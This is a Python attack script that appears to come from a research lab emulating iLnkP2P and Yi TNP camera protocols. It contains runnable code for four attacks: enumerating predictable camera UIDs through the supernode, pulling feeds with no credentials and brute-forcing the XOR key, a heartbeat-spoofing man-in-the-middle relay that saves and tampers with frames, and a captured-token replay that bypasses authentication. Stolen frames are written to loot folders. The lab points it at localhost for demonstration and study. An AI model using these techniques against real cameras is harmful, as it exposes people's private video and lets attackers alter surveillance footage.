"""
attacker.py - demonstrates the documented iLnkP2P weaknesses against the
emulator. The attacker never knows any serial number, UID, address, or password.

Default attack (the two headline CVEs):

  1. ENUMERATE (CVE-2019-11219). The attacker regenerates predictable UIDs
     from the known scheme and asks the SUPERNODE to resolve each one. The
     server is an online-UID oracle, so it reveals which cameras exist and
     where they are - no device contact and no credentials required.

  2. CREDENTIAL-FREE FEED ACCESS (CVE-2019-11220). The attacker punches to a
     located camera and simply asks for the stream. The vulnerable camera has
     no authentication, so it streams. The feed is only XOR-obfuscated with a
     static app key, which the attacker recovers with a known-plaintext attack
     (every packet starts with 0xF1) and then decodes the footage.

  Against the patched camera: enumeration cannot find it (non-enumerable UID),
  and even handed the address the camera refuses to stream without auth.

MITM route-hijack variant (--mitm): the main attack from the research document.
The attacker spoofs the camera's heartbeat (MSG_DEV_LGN) to the supernode,
which updates its routing table. The victim's next lookup resolves to the
attacker's relay, which transparently proxies the session to the real camera
while reading and TAMPERING with the feed in transit.

TNP replay variant (--tnp): the research document's PRIMARY target (Yi
Technology, CVE-2018-3934). The TNP camera adds authentication but reuses one
fixed nonce, so its auth token is constant. The attacker captures that token
from one observed session, then replays it in a fresh session to authenticate
with no password and decrypt the feed. The patched camera's fresh-nonce,
password-bound key defeats the replay.
"""

import socket
import argparse
import os
import sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'system'))

import protocol as p
import jpeg


def recv(sock):
    data, _ = sock.recvfrom(65536)
    return data


# --------------------------------------------------------------------------
# Attack 1: enumerate predictable UIDs through the supernode oracle.
# --------------------------------------------------------------------------
def generate_uids(prefix, start=0, count=10000):
    """Generate candidates from the advertised UID format without protocol helpers."""
    valid_chars = "BCDEFGHJKLMNPRSTUVWXYZ"
    uids = []
    for serial in range(start, start + count):
        checksum = serial % (len(valid_chars) ** 5)
        verification = ""
        for _ in range(5):
            verification = valid_chars[checksum % len(valid_chars)] + verification
            checksum //= len(valid_chars)
        uids.append(f"{prefix}-{serial:07d}-{verification}")
    return uids


def check_uid_online(sock, uid, super_addr):
    """Ask the lab supernode whether one candidate UID is registered."""
    p.send(sock, p.pack(p.MSG_P2P_REQ, {"uid": uid}), super_addr)
    try:
        _, payload = p.unpack(recv(sock))
    except socket.timeout:
        return False, None
    if payload.get("found"):
        return True, (payload["ip"], int(payload["port"]))
    return False, None


def enumerate_cameras(super_addr, prefix, start, count):
    """Generate candidate lab UIDs and retain those online at the supernode."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(0.2)
    found = []
    try:
        for uid in generate_uids(prefix, start, count):
            online, info = check_uid_online(sock, uid, super_addr)
            if online:
                found.append((uid, info[0], info[1]))
    finally:
        sock.close()
    return found


def break_obfuscation(ciphertext):
    """Recover the toy lab's XOR key from its predictable packet header."""
    if len(ciphertext) < 4:
        return None, None
    total = len(ciphertext)
    for key in range(0x10000):
        header = p.deobfuscate(ciphertext[:4], key)
        if header[0] == p.MAGIC and ((header[2] << 8) | header[3]) == total - 4:
            return key, p.deobfuscate(ciphertext, key)
    return None, None


# --------------------------------------------------------------------------
# Attack 2: pull the feed from a located camera with no credentials, then
# break the static-key obfuscation to read the footage.
# --------------------------------------------------------------------------
def steal_feed(dev_addr, loot_dir):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.connect(dev_addr)
    sock.settimeout(2.0)
    os.makedirs(loot_dir, exist_ok=True)

    p.send(sock, p.pack(p.MSG_PUNCH_PKT, {}))
    try:
        recv(sock)   # MSG_P2P_RDY
    except socket.timeout:
        print("[attacker]     no response to punch", flush=True)
        sock.close()
        return False

    p.send(sock, p.pack(p.MSG_DRW, {"cmd": "stream_req"}))   # no password offered

    frames, key = 0, None
    try:
        while True:
            raw = recv(sock)
            if key is None:
                # known-plaintext attack: recover the app key from one packet
                key, cleartext = break_obfuscation(raw)
                if key is None:
                    print("[attacker]     feed is NOT breakable "
                          "(real encryption) - blocked", flush=True)
                    return False
                print(f"[attacker]     broke obfuscation: recovered app key "
                      f"0x{key:04X} by known-plaintext (magic=0xF1)", flush=True)
                pkt = cleartext
            else:
                pkt = p.deobfuscate(raw, key)
            _, pl = p.unpack(pkt)
            if pl.get("cmd") == "frame":
                frames += 1
                jpg = bytes.fromhex(pl["jpg"])
                path = os.path.join(loot_dir, f"stolen_frame_{pl['n']:02d}.jpg")
                with open(path, "wb") as f:
                    f.write(jpg)
                print(f"[attacker]     stole frame {pl['n']} -> {path} "
                      f"({len(jpg)} bytes, opens as an image)", flush=True)
    except socket.timeout:
        pass
    sock.close()
    return frames > 0


# --------------------------------------------------------------------------
# Attack 3: MITM via heartbeat spoofing (the research document's primary
# attack). Spoof the camera's MSG_DEV_LGN → supernode reroutes the UID to
# our relay → we sit between victim and real camera, reading + tampering.
# --------------------------------------------------------------------------
def mitm_relay(super_addr, target_uid, relay_host, relay_port, loot_dir):
    scout = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    scout.settimeout(2.0)

    # 1. Locate the real camera through the supernode
    p.send(scout, p.pack(p.MSG_P2P_REQ, {"uid": target_uid}), super_addr)
    data, _ = scout.recvfrom(65536)
    _, pl = p.unpack(data)
    if not pl.get("found"):
        print(f"[attacker/mitm] target {target_uid} not online", flush=True)
        scout.close()
        return False
    real_cam = (pl["ip"], int(pl["port"]))
    print(f"[attacker/mitm] located real camera at "
          f"{real_cam[0]}:{real_cam[1]}", flush=True)

    # 2. Spoof heartbeat: re-register the UID pointing at OUR relay port.
    #    The supernode accepts the last MSG_DEV_LGN for a UID - no auth.
    p.send(scout, p.pack(p.MSG_DEV_LGN, {"uid": target_uid,
                                          "port": relay_port}), super_addr)
    scout.recvfrom(65536)   # DEV_LGN_ACK
    scout.close()
    print(f"[attacker/mitm] spoofed heartbeat for {target_uid} "
          f"-> supernode now routes to us ({relay_host}:{relay_port})",
          flush=True)

    # 3. Open relay listener + upstream socket to the real camera
    relay = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    relay.bind((relay_host, relay_port))
    relay.settimeout(8.0)

    to_cam = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    to_cam.settimeout(3.0)

    os.makedirs(loot_dir, exist_ok=True)
    print("[attacker/mitm] relay active - waiting for victim...", flush=True)

    frames = 0
    try:
        # 4a. Victim punches us (thinking we are the camera)
        data, victim = relay.recvfrom(65536)
        mt, vpl = p.unpack(data)
        if mt != p.MSG_PUNCH_PKT:
            return False
        print(f"[attacker/mitm] victim connected from "
              f"{victim[0]}:{victim[1]}", flush=True)

        # 4b. Punch the real camera on behalf of the victim
        p.send(to_cam, p.pack(p.MSG_PUNCH_PKT, vpl), real_cam)
        to_cam.recvfrom(65536)   # P2P_RDY from camera

        # 4c. Tell the victim the "camera" is ready
        p.send(relay, p.pack(p.MSG_P2P_RDY, {"uid": target_uid}), victim)
        print("[attacker/mitm] relayed punch - victim believes it "
              "reached the camera", flush=True)

        # 4d. Victim sends stream_req
        data, _ = relay.recvfrom(65536)
        mt, vpl = p.unpack(data)
        p.send(to_cam, p.pack(mt, vpl), real_cam)   # forward to real camera

        # 5. Relay frames: intercept → save → tamper → forward
        key = None
        while True:
            raw, _ = to_cam.recvfrom(65536)

            if key is None:
                key, cleartext = break_obfuscation(raw)
                if key is None:
                    p.send(relay, raw, victim)
                    continue
                print(f"[attacker/mitm] broke feed obfuscation "
                      f"(key 0x{key:04X})", flush=True)
                pkt = cleartext
            else:
                pkt = p.deobfuscate(raw, key)

            _, frame_pl = p.unpack(pkt)
            if frame_pl.get("cmd") == "frame":
                frames += 1
                original = bytes.fromhex(frame_pl["jpg"])
                path = os.path.join(loot_dir,
                                    f"mitm_original_{frame_pl['n']:02d}.jpg")
                with open(path, "wb") as f:
                    f.write(original)
                print(f"[attacker/mitm] intercepted frame {frame_pl['n']} "
                      f"({len(original)} bytes)", flush=True)

                # Tamper: replace the frame with one stamped "HIJACKED"
                tampered = jpeg.frame(frame_pl["n"], stamp="HIJACKED")
                frame_pl["jpg"] = tampered.hex()
                tampered_pkt = p.pack(p.MSG_DRW, frame_pl)
                p.send(relay, p.obfuscate(tampered_pkt, key), victim)
                print(f"[attacker/mitm] forwarded TAMPERED frame "
                      f"{frame_pl['n']} to victim", flush=True)
            else:
                p.send(relay, raw, victim)

    except socket.timeout:
        pass

    relay.close()
    to_cam.close()
    print(f"[attacker/mitm] >>> MITM COMPLETE: intercepted + tampered "
          f"{frames} frames", flush=True)
    return frames > 0


# --------------------------------------------------------------------------
# Attack 4: TNP nonce-reuse auth bypass (Yi Technology, CVE-2018-3934).
# The TNP camera reuses ONE fixed nonce every session, so its auth token is
# constant and rides the wire in the clear. The attacker CAPTURES that token
# from one observed session (here via an on-path relay), then in a FRESH,
# independent session REPLAYS it: the camera accepts it with no password (the
# bypass), and because the feed key is derived from that same wire token, the
# attacker reconstructs the key and decrypts the stream.
# --------------------------------------------------------------------------
def tnp_attack(super_addr, target_uid, relay_host, relay_port, loot_dir):
    scout = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    scout.settimeout(2.0)

    p.send(scout, p.pack(p.MSG_P2P_REQ, {"uid": target_uid}), super_addr)
    _, pl = p.unpack(recv(scout))
    if not pl.get("found"):
        print(f"[attacker/tnp] target {target_uid} not online", flush=True)
        scout.close()
        return False
    real_cam = (pl["ip"], int(pl["port"]))

    # Spoof the heartbeat so the victim's session is routed through our relay.
    p.send(scout, p.pack(p.MSG_DEV_LGN, {"uid": target_uid, "port": relay_port}),
           super_addr)
    scout.recvfrom(65536)   # DEV_LGN_ACK
    scout.close()
    print(f"[attacker/tnp] located camera {real_cam[0]}:{real_cam[1]}, "
          f"spoofed heartbeat -> on-path at {relay_host}:{relay_port}", flush=True)

    relay = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    relay.bind((relay_host, relay_port))
    relay.settimeout(8.0)
    to_cam = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    to_cam.settimeout(3.0)

    captured_token = None
    try:
        # Transparently relay one legit session, reading the token in transit.
        data, victim = relay.recvfrom(65536)          # victim punch
        p.send(to_cam, data, real_cam)
        to_cam.recvfrom(65536)                        # P2P_RDY
        p.send(relay, p.pack(p.MSG_P2P_RDY, {"uid": target_uid}), victim)

        data, _ = relay.recvfrom(65536)               # auth_init
        p.send(to_cam, data, real_cam)
        resp, _ = to_cam.recvfrom(65536)              # challenge
        p.send(relay, resp, victim)

        data, _ = relay.recvfrom(65536)               # auth_resp (carries the token)
        _, vpl = p.unpack(data)
        captured_token = vpl.get("token")
        print(f"[attacker/tnp] captured auth token on the wire: "
              f"{captured_token}", flush=True)
        p.send(to_cam, data, real_cam)
        resp, _ = to_cam.recvfrom(65536)              # auth_ok
        p.send(relay, resp, victim)

        data, _ = relay.recvfrom(65536)               # stream_req
        p.send(to_cam, data, real_cam)
        while True:                                   # relay the pushed feed on
            frame, _ = to_cam.recvfrom(65536)
            p.send(relay, frame, victim)
    except socket.timeout:
        pass
    relay.close()
    to_cam.close()

    if not captured_token:
        print("[attacker/tnp] no token observed", flush=True)
        return False

    return _tnp_replay(real_cam, captured_token, loot_dir)


def _tnp_replay(dev_addr, token, loot_dir):
    """Fresh session, no password: replay the captured token and decrypt."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.connect(dev_addr)
    sock.settimeout(2.0)
    os.makedirs(loot_dir, exist_ok=True)

    p.send(sock, p.pack(p.MSG_PUNCH_PKT, {}))
    try:
        recv(sock)   # P2P_RDY
    except socket.timeout:
        print("[attacker/tnp]     no response to punch", flush=True)
        sock.close()
        return False

    p.send(sock, p.pack(p.MSG_DRW, {"cmd": "auth_init"}))
    _, pl = p.unpack(recv(sock))
    nonce = bytes.fromhex(pl["nonce"])
    p.send(sock, p.pack(p.MSG_DRW, {"cmd": "auth_resp", "token": token}))  # REPLAY
    _, pl = p.unpack(recv(sock))
    if pl.get("cmd") != "auth_ok":
        print("[attacker/tnp]     replay REJECTED (fresh nonce) - blocked", flush=True)
        sock.close()
        return False
    print("[attacker/tnp]     authenticated by REPLAY with NO password "
          "(reused nonce) - CVE-2018-3934 bypass", flush=True)
    skey = p.tnp_session_key(token, nonce)   # key reconstructed from wire values

    p.send(sock, p.pack(p.MSG_DRW, {"cmd": "stream_req"}))
    frames = 0
    try:
        while True:
            _, pl = p.unpack(recv(sock))
            if pl.get("cmd") == "frame":
                frames += 1
                jpg = p.stream_xor(skey, pl["ctr"], bytes.fromhex(pl["ct"]))
                path = os.path.join(loot_dir, f"tnp_frame_{pl['n']:02d}.jpg")
                with open(path, "wb") as f:
                    f.write(jpg)
                print(f"[attacker/tnp]     decrypted frame {pl['n']} -> {path} "
                      f"({len(jpg)} bytes, opens as an image)", flush=True)
    except socket.timeout:
        pass
    sock.close()
    return frames > 0


def run(super_host, super_port, prefix, start, count):
    super_addr = (super_host, super_port)
    print("[attacker] enumerating predictable UIDs via the supernode "
          "(serials unknown)...", flush=True)
    found = enumerate_cameras(super_addr, prefix, start, count)
    if not found:
        print("[attacker] no cameras found by enumeration", flush=True)
        return False
    for uid, ip, port in found:
        print(f"[attacker] enumeration HIT: {uid} is online at {ip}:{port}", flush=True)

    uid, ip, port = found[0]
    loot_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "stolen_feed")
    print(f"[attacker] pulling feed from {uid} with NO credentials...", flush=True)
    ok = steal_feed((ip, port), loot_dir)
    if ok:
        print(f"[attacker] >>> FEED EXFILTRATED without credentials "
              f"(saved to {loot_dir})", flush=True)
    else:
        print("[attacker] >>> access BLOCKED", flush=True)
    return ok


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--super-host", default="127.0.0.1")
    ap.add_argument("--super-port", type=int, default=p.SUPERNODE_PORT)
    ap.add_argument("--prefix", default=p.UID_PREFIX)
    ap.add_argument("--start", type=int, default=0)
    ap.add_argument("--count", type=int, default=300)
    ap.add_argument("--mitm", action="store_true", help="MITM via heartbeat spoofing")
    ap.add_argument("--mitm-uid", default="", help="target UID to hijack")
    ap.add_argument("--mitm-relay-port", type=int, default=40099)
    ap.add_argument("--tnp", action="store_true", help="TNP replay bypass (CVE-2018-3934)")
    ap.add_argument("--tnp-uid", default="", help="target TNP UID")
    args = ap.parse_args()
    if args.mitm:
        loot = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "mitm_loot")
        mitm_relay((args.super_host, args.super_port), args.mitm_uid,
                   args.super_host, args.mitm_relay_port, loot)
    elif args.tnp:
        loot = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "tnp_loot")
        tnp_attack((args.super_host, args.super_port), args.tnp_uid,
                   args.super_host, args.mitm_relay_port, loot)
    else:
        run(args.super_host, args.super_port, args.prefix, args.start, args.count)
